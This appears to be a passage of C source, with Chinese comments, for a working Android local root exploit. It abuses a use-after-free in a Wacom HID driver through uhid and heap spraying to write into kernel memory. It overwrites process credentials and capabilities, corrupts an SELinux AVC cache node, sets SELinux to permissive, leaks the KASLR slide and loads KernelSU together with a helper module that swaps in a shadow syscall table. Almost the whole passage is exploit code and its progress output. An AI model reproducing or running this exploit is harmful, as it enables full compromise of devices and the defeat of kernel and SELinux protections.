    if (missing > 2) {
        free(image);
        return -1;
    }

    fd = (int)syscall(SYS_memfd_create, "ksu", 1U);
    if (fd < 0) {
        printf("KSU_LOAD_FAIL stage=memfd errno=%d\n", errno);
        free(image);
        return -1;
    }
    while (done < size) {
        ssize_t n = write(fd, image + done, size - done);

        if (n <= 0) {
            printf("KSU_LOAD_FAIL stage=write errno=%d\n", errno);
            free(image);
            close(fd);
            return -1;
        }
        done += (size_t)n;
    }
    free(image);
    if (lseek(fd, 0, SEEK_SET) != 0) {
        printf("KSU_LOAD_FAIL stage=lseek errno=%d\n", errno);
        close(fd);
        return -1;
    }

    errno = 0;
    fflush(stdout);
    result = (int)syscall(SYS_finit_module, fd, "", ksu_finit_flags);
    saved_errno = result ? errno : 0;
    printf("KSU_FINIT_MODULE result=%d errno=%d (%s)\n",
           result, saved_errno, result ? strerror(saved_errno) : "ok");
    close(fd);

    if (result == 0)
        return 0;
    if (saved_errno == EEXIST) {
        printf("[*] EEXIST：同名模块已经在内核里\n");
        return 0;
    }
    return -1;
}

/*
 * /proc/modules 里的模块基址在第 6 列。kptr_restrict 已被上面的 UAF 写清掉，
 * 这里读到的才是真地址。
 */
static unsigned long long kernelsu_module_base(void)
{
    char line[256];
    FILE *fp = fopen("/proc/modules", "re");
    unsigned long long base = 0;

    if (!fp)
        return 0;
    while (fgets(line, sizeof(line), fp)) {
        if (!strncmp(line, "kernelsu ", 9)) {
            char *p = line;
            int column = 0;

            while (*p && column < 5) {
                if (*p == ' ') {
                    column++;
                    while (*p == ' ')
                        p++;
                    continue;
                }
                p++;
            }
            if (column >= 5)
                base = strtoull(p, NULL, 16);
            break;
        }
    }
    fclose(fp);
    return base;
}

struct ksufd_data_patch {
    const char *name;
    unsigned long long value;
    size_t size;
};

/*
 * 辅助模块在 setresuid / invoke_syscall 入口挂 kprobe，把 syscall 表指针换成
 * 影子表。KSU 自己写 sys_call_table[18] 失败，所以这一步只能由它补。
 *
 * 运行时参数在 finit_module 之前写进镜像的 .data：模块里不查符号也不读
 * /proc/modules，避免 CFI 类型不匹配。
 */
static int ksufd_errno;

static int load_ksufd_module(unsigned int target_uid)
{
    unsigned char *image = NULL;
    size_t size = 0;
    size_t done = 0;
    int patched = 0;
    int missing = 0;
    int data_patched = 0;
    const Elf64_Ehdr *header;
    const Elf64_Shdr *sections;
    const Elf64_Shdr *symtab = NULL;
    const Elf64_Shdr *strtab;
    const Elf64_Sym *symbols;
    const char *names;
    size_t count;
    int fd;
    int result;
    int index;

    if (ksu_read_file(ksufd_module_path, &image, &size)) {
        printf("KSUFD_LOAD_FAIL stage=read path=%s errno=%d\n", ksufd_module_path, errno);
        return -1;
    }
    if (ksu_patch_module(image, size, &patched, &missing) || missing) {
        printf("KSUFD_LOAD_FAIL stage=patch patched=%d missing=%d\n", patched, missing);
        free(image);
        return -1;
    }

    header = (const Elf64_Ehdr *)image;
    sections = (const Elf64_Shdr *)(image + header->e_shoff);
    for (index = 0; index < header->e_shnum; index++)
        if (sections[index].sh_type == SHT_SYMTAB)
            symtab = &sections[index];
    if (!symtab) {
        printf("KSUFD_LOAD_FAIL stage=symtab\n");
        free(image);
        return -1;
    }
    strtab = &sections[symtab->sh_link];
    symbols = (const Elf64_Sym *)(image + symtab->sh_offset);
    names = (const char *)(image + strtab->sh_offset);
    count = symtab->sh_size / sizeof(Elf64_Sym);

    {
        /* 只传 slide，text 基址与 dispatcher 由模块自己遍历 modules 链表算。
         * SELinux 隐藏那几项要从 KSU 模块里解析内部函数地址，这里拿不到，
         * 先留 0：影子表和 fd 安装照常工作，只是隐藏功能不生效。 */
        struct ksufd_data_patch patches[] = {
            { "g_kernel_slide", kernel_slide, sizeof(unsigned long long) },
            { "g_ksu_base", 0, sizeof(unsigned long long) },
            { "g_target_uid", target_uid, sizeof(unsigned int) },
            { "g_syscall_table", 0, sizeof(unsigned long long) },
            { "g_dispatcher", 0, sizeof(unsigned long long) },
            { "g_dispatcher_slot", 0, sizeof(unsigned int) },
            { "g_ksu_patch_text", 0, sizeof(unsigned long long) },
            { "g_ksu_my_context", 0, sizeof(unsigned long long) },
            { "g_ksu_my_access", 0, sizeof(unsigned long long) },
            { "g_ksu_my_status", 0, sizeof(unsigned long long) },
            { "g_ksu_my_setprocattr", 0, sizeof(unsigned long long) },
            { "g_ksu_my_setxattr", 0, sizeof(unsigned long long) },
            { "g_selinux_setprocattr", 0, sizeof(unsigned long long) },
        };
        const size_t patch_count = sizeof(patches) / sizeof(patches[0]);
        size_t j;

        for (index = 0; index < (int)count; index++) {
            const char *name;

            if (symbols[index].st_shndx == SHN_UNDEF || !symbols[index].st_name)
                continue;
            if (symbols[index].st_shndx >= header->e_shnum)
                continue;
            name = names + symbols[index].st_name;
            for (j = 0; j < patch_count; j++) {
                unsigned char *slotp;

                if (strcmp(name, patches[j].name))
                    continue;
                slotp = image + sections[symbols[index].st_shndx].sh_offset +
                        symbols[index].st_value;
                memcpy(slotp, &patches[j].value, patches[j].size);
                data_patched++;
                break;
            }
        }
        /* 少填一个，模块里对应目标就是 0：kprobe 装上了却拦不住任何东西，
         * 表面成功实际静默失效，直接判失败更安全。 */
        if (data_patched != (int)patch_count) {
            printf("KSUFD_LOAD_FAIL stage=data patched=%d expected=%d\n",
                   data_patched, (int)patch_count);
            free(image);
            return -1;
        }
    }
    printf("KSUFD_PATCH patched=%d data=%d uid=%u slide=%#llx\n",
           patched, data_patched, target_uid, kernel_slide);

    fd = (int)syscall(SYS_memfd_create, "ksufd", 1U);
    if (fd < 0) {
        printf("KSUFD_LOAD_FAIL stage=memfd errno=%d\n", errno);
        free(image);
        return -1;
    }
    while (done < size) {
        ssize_t wrote = write(fd, image + done, size - done);

        if (wrote < 0 && errno == EINTR)
            continue;
        if (wrote <= 0)
            break;
        done += (size_t)wrote;
    }
    free(image);
    if (done != size || lseek(fd, 0, SEEK_SET) != 0) {
        printf("KSUFD_LOAD_FAIL stage=write done=%zu size=%zu errno=%d\n", done, size, errno);
        close(fd);
        return -1;
    }
    errno = 0;
    result = (int)syscall(SYS_finit_module, fd, "", 0);
    /* EEXIST 表示同名模块已在内核里，调用方要当成成功处理 */
    ksufd_errno = result ? errno : 0;
    printf("KSUFD_FINIT_MODULE result=%d errno=%d\n", result, ksufd_errno);
    close(fd);
    return result;
}

/* 用改好的 cred 写一次 enforce，看策略放不放 */
static void try_enforce(void)
{
    char val[16];
    int fd;
    ssize_t n;

    fd = open(SELINUX_ENFORCE, O_WRONLY);
    if (fd < 0) {
        printf("[-] open %s 失败: %s (errno=%d)\n",
               SELINUX_ENFORCE, strerror(errno), errno);
        return;
    }

    errno = 0;
    n = write(fd, "0", 1);
    printf("[*] write \"0\": n=%zd errno=%d (%s)\n", n, errno, strerror(errno));
    close(fd);

    fd = open(SELINUX_ENFORCE, O_RDONLY);
    if (fd < 0) {
        printf("[-] 回读 open 失败: %s\n", strerror(errno));
        return;
    }
    n = read(fd, val, sizeof(val) - 1);
    if (n > 0) {
        val[n] = 0;
        printf("[*] enforce 现值: %s", val);
    }
    close(fd);

    /* 默认写回去，避免把系统留在 permissive；P6 加载模块时要停在 0 */
    if (!enforce_keep_permissive && n > 0 && val[0] == '0') {
        fd = open(SELINUX_ENFORCE, O_WRONLY);
        if (fd >= 0) {
            n = write(fd, "1", 1);
            printf("[*] 已写回 \"1\": n=%zd\n", n);
            close(fd);
        }
    }
}

/* 做一次 UAF 写：把 8 字节固定词写到 target */
static int uaf_write(unsigned long long target, long spray_n, long spread_ms,
                     unsigned char *buf, int mode)
{
    int fd_t = -1, fd_p = -1;
    int rc = -1;

    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;

    if (uhid_create(fd_t, "wacom-pair-touch", PID_TOUCH, PHYS_PAIR,
                    rdesc_touch, sizeof(rdesc_touch)) < 0)
        goto out;
    usleep(800 * 1000);

    if (uhid_create(fd_p, "wacom-pair-pad", PID_PAD, PHYS_PAIR,
                    rdesc_pad, sizeof(rdesc_pad)) < 0)
        goto out;
    sleep(2);

    /* 状态位推到 1 */
    {
        unsigned char r[2] = { 0x02, 0x00 };

        uhid_report(fd_p, r, sizeof(r));
    }
    usleep(500 * 1000);

    phase("DESTROY_TOUCH");
    uhid_destroy(fd_t);
    fd_t = -1;
    usleep(500 * 1000);

    phase("SPRAY");
    build_fake_dev(buf, SPRAY_LEN, target, mode);
    if (spray_spread(spray_n, spread_ms, buf) < 0)
        goto out;
    usleep(100 * 1000);

    phase("TRIGGER");
    {
        /*
         * mode 2 要 value=1：报 TOUCHONOFF=0，驱动把 is_touch_on 置 0，
         * input_report_switch 收到的是 !0 = 1；假 dev 的 sw 位也要预置 0。
         * 其余模式要 value=0：报 1，is_touch_on=1，switch 得 0。
         */
        unsigned char r[2] = { 0x02, (mode == 2) ? 0x00 : 0x01 };

        uhid_report(fd_p, r, sizeof(r));
    }
    usleep(300 * 1000);
    rc = 0;

out:
    if (fd_p >= 0)
        uhid_destroy(fd_p);
    if (fd_t >= 0)
        uhid_destroy(fd_t);
    return rc;
}

/*
 * 加载 KSU 之前必须先掐掉 __tracepoint_sys_enter 的 funcs 指针。它的 handler
 * 会把 syscallno 改成空槽 18，而接管用的 dispatcher 要写进 .rodata 里的
 * sys_call_table[18]，本机写不进去。不掐，加载完 execve 直接 ENOSYS。
 * tracepoint 结构在 .data，用零词写 0 即可。
 */
static void defuse_sys_enter(unsigned char *buf, long spray_n, long spread_ms)
{
    unsigned long long addr = LINK_TRACEPOINT_SYS_ENTER + kernel_slide +
                              LINK_TRACEPOINT_FUNCS_OFF;

    printf("[*] 清 __tracepoint_sys_enter->funcs: 0x%llx\n", addr);
    if (uaf_write(addr, spray_n, spread_ms, buf, 1) < 0)
        fprintf(stderr, "[-] 清 funcs 的 UAF 写失败\n");
    spray_drain();
    usleep(200 * 1000);
}

int main(int argc, char **argv)
{
    unsigned long long cred = 0, target, avc_node = 0;
    int attempt;
    unsigned long long avc_base = 0;
    int do_load = 0;
    int app_mode = 0;
    long spray_n = 4096, spread_ms = 300;
    unsigned int ssid = 0;
    struct avc_state st, st2;
    unsigned char *buf;

    buf = malloc(SPRAY_LEN);
    if (!buf)
        return 1;

    /* 先吃环境变量给的路径，后面 argv 仍可覆盖 */
    pick_env_paths();

    phase("START");
    printf("[*] uid=%d euid=%d\n", getuid(), geteuid());

    if (argc > 1 && strcmp(argv[1], "--run") == 0) {
        unsigned long long slide;

        /*
         * App 模式：内核地址全部现算。uid=2000 读不到 /proc/kallsyms，
         * 只能靠 kprobe 读 ksys_write 的 lr 反推 slide。
         */
        app_mode = 1;
        printf("[*] %s：取 KASLR slide\n", KSU_DISPLAY_NAME);
        fflush(stdout);

        slide = read_slide();
        if (!slide) {
            fprintf(stderr, "[-] 取不到 slide，KASLR 泄漏失败\n");
            printf("KSU_STATE FAIL\n");
            fflush(stdout);
            free(buf);
            return 1;
        }
        if (slide & 0x1fffffULL) {
            fprintf(stderr, "[-] slide=0x%llx 没对齐 2MB，算错了\n", slide);
            printf("KSU_STATE FAIL\n");
            fflush(stdout);
            free(buf);
            return 1;
        }
        kernel_slide = slide;
        avc_base = LINK_SELINUX_AVC + slide;
        printf("[+] slide=0x%llx\n", slide);
        printf("[*] selinux_avc=0x%llx\n", (unsigned long long)avc_base);

        spray_n = 4096;
        spread_ms = 300;
        avc_node = 1;               /* 1 = 自己去读 AVC 槽 */
        do_load = 1;
        /* 加载 KSU 期间要留 permissive，之后由它自己把 enforce 拨回 1 */
        enforce_keep_permissive = 1;
    }

    if (!app_mode && argc > 1 && strcmp(argv[1], "-") != 0) {
        cred = strtoull(argv[1], NULL, 0);
        printf("[*] 使用外部给点的 cred=0x%llx\n", cred);
    } else {
        trace_write(TRACE_DIR "/trace", "", 0);
        trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
        trace_write(TRACE_DIR "/kprobe_events", "-:irq/vtc\n", 1);
        if (trace_write(TRACE_DIR "/kprobe_events",
                        "p:irq/vtc __set_task_comm tsk=%x0:x64 "
                        "cred=+0x908(%x0):x64 comm=$comm:string\n", 1) < 0) {
            fprintf(stderr, "挂探针失败\n");
            return 1;
        }
        trace_write(TRACE_DIR "/events/irq/enable", "1\n", 0);
        trace_write(TRACE_DIR "/tracing_on", "1\n", 0);
        usleep(200 * 1000);

        cred = read_self_cred();

        /* 跟踪保持开启：try_enforce 阶段还要靠外部挂的 avc_denied 探针取 ssid */
        trace_write(TRACE_DIR "/kprobe_events", "-:irq/vtc\n", 1);

        if (!cred) {
            fprintf(stderr, "没从 trace 里拿到 cred\n");
            printf("KSU_STATE FAIL\n");
            fflush(stdout);
            free(buf);
            return 1;
        }
        printf("[+] cred=0x%llx\n", cred);
    }
    if (!app_mode) {
        if (argc > 2)
            spray_n = atol(argv[2]);
        if (argc > 3)
            spread_ms = atol(argv[3]);
    }
    if (!app_mode) {
        if (argc > 4) {
            if (strcmp(argv[4], "self") == 0)
                avc_node = 1;   /* 1 表示自读槽，不用外部给的地址 */
            else
                avc_node = strtoull(argv[4], NULL, 0);
        }
        /* selinux_avc 运行时地址；给了才做“清空槽 -> 重建 -> 写槽首”那套 */
        if (argc > 5) {
            avc_base = strtoull(argv[5], NULL, 0);
            /*
             * 内核直映射段在 0xffffff80_00000000 以上。给错就会把 UAF 写到
             * 用户态地址，vals 一落地就是 oops，宁可在这里拦住。
             */
            if (avc_base < 0xffffff8000000000ULL) {
                fprintf(stderr, "[-] avc_base=0x%llx 不是内核地址，拒绝\n", avc_base);
                return 1;
            }
        }

        /* argv[6] = kernel slide；给了就一路走到模块加载 */
        if (argc > 6) {
            kernel_slide = strtoull(argv[6], NULL, 0);
            if (argc > 7)
                ksu_module_path = argv[7];
            if (argc > 8)
                ksu_finit_flags = (int)strtol(argv[8], NULL, 0);
            do_load = 1;
            printf("[*] kernel_slide=0x%llx  KSU 模块=%s flags=%d\n",
                   kernel_slide, ksu_module_path, ksu_finit_flags);
        }
    }
    /* 要加载模块就必须让 enforce 停在 0，否则 finit_module 会被策略拦 */
    if (do_load)
        enforce_keep_permissive = 1;

    if (spray_setup() < 0)
        return 1;

    for (int i = 0; i < N_TARGETS; i++) {
        target = cred + targets[i].off;
        printf("[*] 第 %d/%d 轮：cred+0x%x (%s) -> 0x%llx\n",
               i + 1, N_TARGETS, targets[i].off, targets[i].name, target);
        if (uaf_write(target, spray_n, spread_ms, buf, 0) < 0)
            fprintf(stderr, "[-] 第 %d 轮 UAF 写失败\n", i + 1);

        /* 每一轮都是独立 UAF，槽位必须重新回收 */
        spray_drain();
        usleep(200 * 1000);
    }

    /*
     * finit_module 的 may_init_module() 只认 CAP_SYS_MODULE（cap_effective bit16）。
     * 开关词落进 cap_effective 得到的是 0x000e0005，恒缺 bit16；把同一个词往
     * cap_effective-2 处落，0x0e 落进 cap[0] 低 16 位、0x01 落进高 16 位，
     * 得到 0x0001000e，bit16 就有了。
     */
    if (do_load) {
        target = cred + OFF_CRED_CAP_EFFECTIVE - 2;
        printf("[*] 补 CAP_SYS_MODULE：cred+0x3e -> 0x%llx\n", target);
        if (uaf_write(target, spray_n, spread_ms, buf, 2) < 0)
            fprintf(stderr, "[-] cap 补射 UAF 写失败\n");
        spray_drain();
        usleep(200 * 1000);
    }

    if (avc_node) {
        unsigned int hash;

        /*
         * 先打一次 enforce：此时还是 1，写入必被 AVC 拒，但 avc_has_perm 会
         * 把 (本进程 sid, SECINITSID_SECURITY, SECCLASS_SECURITY) 这条决策
         * 建进缓存，之后读槽才拿得到真节点。
         */
        phase("WARMUP");
        st = probe_avc_state("p3sid");
        ssid = st.ssid;
        hash = (ssid ^ (2u << 2) ^ (1u << 4)) & 511u;
        printf("[*] WARMUP: ssid=%u avd=0x%llx avd.flags=0x%x\n", st.ssid, st.avd, st.flags);

        /*
         * 单次 UAF 写有失手率：spray 没抢到原槽时 vals 指针写空，avd.flags
         * 保持 0，后面的 finit_module 就会被 SELinux 以 EPERM 拦掉。AVC 是
         * 整条链的必经点，逐轮重试，每轮重新清槽 + 重建 + 重读节点。
         */
        st2.flags = 0;
        for (attempt = 0; attempt < AVC_ATTEMPTS; attempt++) {
            unsigned long long node = avc_node;

            if (attempt) {
                phase("AVC_RETRY");
                printf("[*] AVC 第 %d 次重试（上轮写后 flags 仍为 0）\n",
                       attempt);
                usleep(200 * 1000);
            }

            /*
             * 槽首是 hash 到同一格的最近插入节点，未必是本进程那条决策。
             * 先把整格清掉，再触发一次让目标决策重新 compute+insert，
             * 它就成了表头，写入 +0x1c 才打得准。
             */
            if (avc_base) {
                unsigned long long slot = avc_base + 0x8 +
                                          (unsigned long long)hash * 8;

                phase("CLEAR_SLOT");
                if (!attempt)
                    printf("[*] 清空 slot 0x%llx\n", slot);
                if (uaf_write(slot, spray_n, spread_ms, buf, 1) < 0)
                    fprintf(stderr, "[-] 清空槽 UAF 写失败\n");
                spray_drain();
                usleep(200 * 1000);

                phase("REBUILD");
                try_enforce();
                usleep(100 * 1000);
            }

            if (avc_node == 1)
                node = read_avc_node(ssid);
            printf("[*] avc_node=0x%llx  target=0x%llx\n", node, node + 0x1c);

            if (!node || node < 0xffffff8000000000ULL) {
                fprintf(stderr, "[-] 槽里读不到有效内核指针（0x%llx）\n", node);
                continue;
            }

            phase("AVC_NODE");
            if (uaf_write(node + 0x1c, spray_n, spread_ms, buf, 0) < 0) {
                fprintf(stderr, "[-] avc_node UAF 写失败\n");
                continue;
            }
            spray_drain();
            usleep(200 * 1000);

            /* 写入之后再看一次 AVC 侧读到的 flags，判断写入到底有没有生效 */
            phase("VERIFY");
            st2 = probe_avc_state("p3enf");
            printf("[*] VERIFY: avd=0x%llx avd.flags=0x%x（写前 0x%x）\n",
                   st2.avd, st2.flags, st.flags);
            if (st2.flags)
                break;
        }
        printf("[*] AVC 最终 flags=0x%x（共试 %d 轮）\n",
               st2.flags, attempt ? attempt + 1 : 1);
    }

    phase("CHECK");
    printf("[*] uid=%d euid=%d\n", getuid(), geteuid());
    dump_caps();

    phase("ENFORCE");
    try_enforce();
    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "0\n", 0);

    if (do_load) {
        phase("KSU_LOAD");
        if (load_kernelsu_module() == 0) {
            char line[256];
            FILE *fp;
            int rc;

            phase("KSU_OK");
            {
                /*
                 * late load 模式下 KSU 的 init 会调 escape_to_root_for_init()，
                 * 把加载模块的这个进程直接提成 u:r:ksu:s0。这里确认一下。
                 */
                char ctx[256] = {0};
                int cf = open("/proc/self/attr/current", O_RDONLY);
                ssize_t cn = -1;

                if (cf >= 0) { cn = read(cf, ctx, sizeof(ctx)-1); close(cf); }
                if (cn > 0) { while (cn > 0 && (ctx[cn-1]=='\n' || ctx[cn-1]==0)) ctx[--cn]=0; }
                printf("[*] KSU 后 context=%s euid=%d uid=%d\n", cn > 0 ? ctx : "?", geteuid(), getuid());
                fflush(stdout);
            }
            /*
             * ksufd 就位后 shadow[18] 已经是 KSU 的 dispatcher，KSU 的 sys_enter
             * handler 即使把 syscallno 改成 18 也能正确落地，所以正常路径下
             * 不再清 funcs —— 清了 KSU 的 handler 就不跑，管理器永远拿不到 fd。
             * 只有 ksufd 没装上时才退回去 defuse 保命：系统可用，KSU 功能不通。
             */
            phase("KSUFD");
            rc = load_ksufd_module(KSU_MANAGER_UID);
            if (rc && ksufd_errno == EEXIST) {
                printf("[*] ksufd 已在内核里（EEXIST）\n");
                rc = 0;
            }
            if (rc == 0) {
                phase("KSUFD_OK");
                ksu_state = KSU_STATE_READY;
            } else {
                phase("DEFUSE");
                defuse_sys_enter(buf, spray_n, spread_ms);
                phase("KSUFD_FAIL");
                /* 模块进了内核但影子表没就位，su 一定不通，只能算半成品 */
                ksu_state = KSU_STATE_PARTIAL;
            }

            fp = fopen("/proc/modules", "re");
            if (fp) {
                while (fgets(line, sizeof(line), fp))
                    if (!strncmp(line, "kernelsu ", 9) || !strncmp(line, "ksufd ", 6))
                        printf("[*] /proc/modules: %s", line);
                fclose(fp);
            }
        } else {
            phase("KSU_FAIL");
            ksu_state = KSU_STATE_FAIL;
        }
    }

    if (geteuid() == 0) {
        /*
         * 结论行用纯文本：App 的终端面板按纯文本渲染，ANSI 颜色码会被剥掉，
         * 带着颜色前缀会让调用方的字符串匹配失效。
         */
        if (ksu_state == KSU_STATE_READY)
            printf("[+] 提权成功！%s 已加载。\n", KSU_DISPLAY_NAME);
        else
            printf("[+] 提权成功！\n[!] %s 未加载，详见上方 KSU_LOAD_FAIL\n",
                   KSU_DISPLAY_NAME);
        printf("KSU_STATE %s\n",
               ksu_state == KSU_STATE_READY ? "READY" :
               ksu_state == KSU_STATE_PARTIAL ? "PARTIAL" : "FAIL");
        if (ksu_state != KSU_STATE_READY) {
            printf("[!] 已取得 root，但 %s 这次没能接管 su。\n", KSU_DISPLAY_NAME);
            printf("[!] 请重启设备后重新执行提权；若仍然失败，请把完整终端日志反馈。\n");
            printf("KSU_REBOOT_REQUIRED reason=ksu_not_usable\n");
        }
        phase("OK");
    } else {
        printf("KSU_STATE FAIL\n");
        phase("FAIL");
    }

    fflush(stdout);
    free(buf);
    return ksu_state == KSU_STATE_READY ? 0 : 1;
}


#undef main
int main(int argc, char **argv)
{
    unsigned long long slide;
    int rc;

    /* 按当前内核 build 选符号表（lhasa 用 v3），必须在读模块前完成。 */
    select_ksu_table();
    if (argc < 2) {
        fprintf(stderr, "usage: %s <slide_hex> [ksu.ko] [ksufd.ko]\n", argv[0]);
        return 2;
    }
    slide = strtoull(argv[1], NULL, 16);
    kernel_slide = slide;
    if (argc > 2) ksu_module_path = argv[2];
    if (argc > 3) ksufd_module_path = argv[3];
    printf("KSU_LOADER_START slide=%#llx ksu=%s ksufd=%s uid=%d euid=%d\n",
           slide, ksu_module_path, ksufd_module_path, getuid(), geteuid());
    fflush(stdout);

    enforce_keep_permissive = 1;
    try_enforce();

    /* 第四参 "ksufd"：跳过 kernelsu 加载，直接装影子表（kernelsu 已由 init_boot 加载） */
    if (argc > 4 && strcmp(argv[4], "ksufd") == 0) {
        int r2 = load_ksufd_module(KSU_MANAGER_UID);

        printf("KSU_LOADER_KSUFD rc=%d ksufd_errno=%d\n", r2, ksufd_errno);
        printf("KSU_LOADER_DONE rc=%d\n", r2);
        return r2 == 0 ? 0 : 1;
    }

    rc = load_kernelsu_module();
    printf("KSU_LOADER_KSU rc=%d\n", rc);
    fflush(stdout);
    if (rc == 0) {
        int r2 = load_ksufd_module(KSU_MANAGER_UID);
        printf("KSU_LOADER_KSUFD rc=%d ksufd_errno=%d\n", r2, ksufd_errno);
        if (r2 != 0 && ksufd_errno == 17) r2 = 0;
        rc = r2;
    } else {
        /* kernelsu 重载失败（blacklist EPERM）时退一步：init_boot 已加载 kernelsu，直接装 ksufd */
        int r2 = load_ksufd_module(KSU_MANAGER_UID);

        printf("KSU_LOADER_KSFD_FALLBACK rc=%d ksufd_errno=%d\n", r2, ksufd_errno);
        if (r2 == 0) rc = 0;
    }
    printf("KSU_LOADER_DONE rc=%d\n", rc);
    return rc == 0 ? 0 : 1;
}

/* 同进程版：p2_ksu 在 cap_eff=full 的进程里直接调用（exec 子进程没有 cap） */
int ksu_loader_load_ksufd(unsigned int uid, unsigned long long slide)
{
    kernel_slide = slide;
    return load_ksufd_module(uid);
}
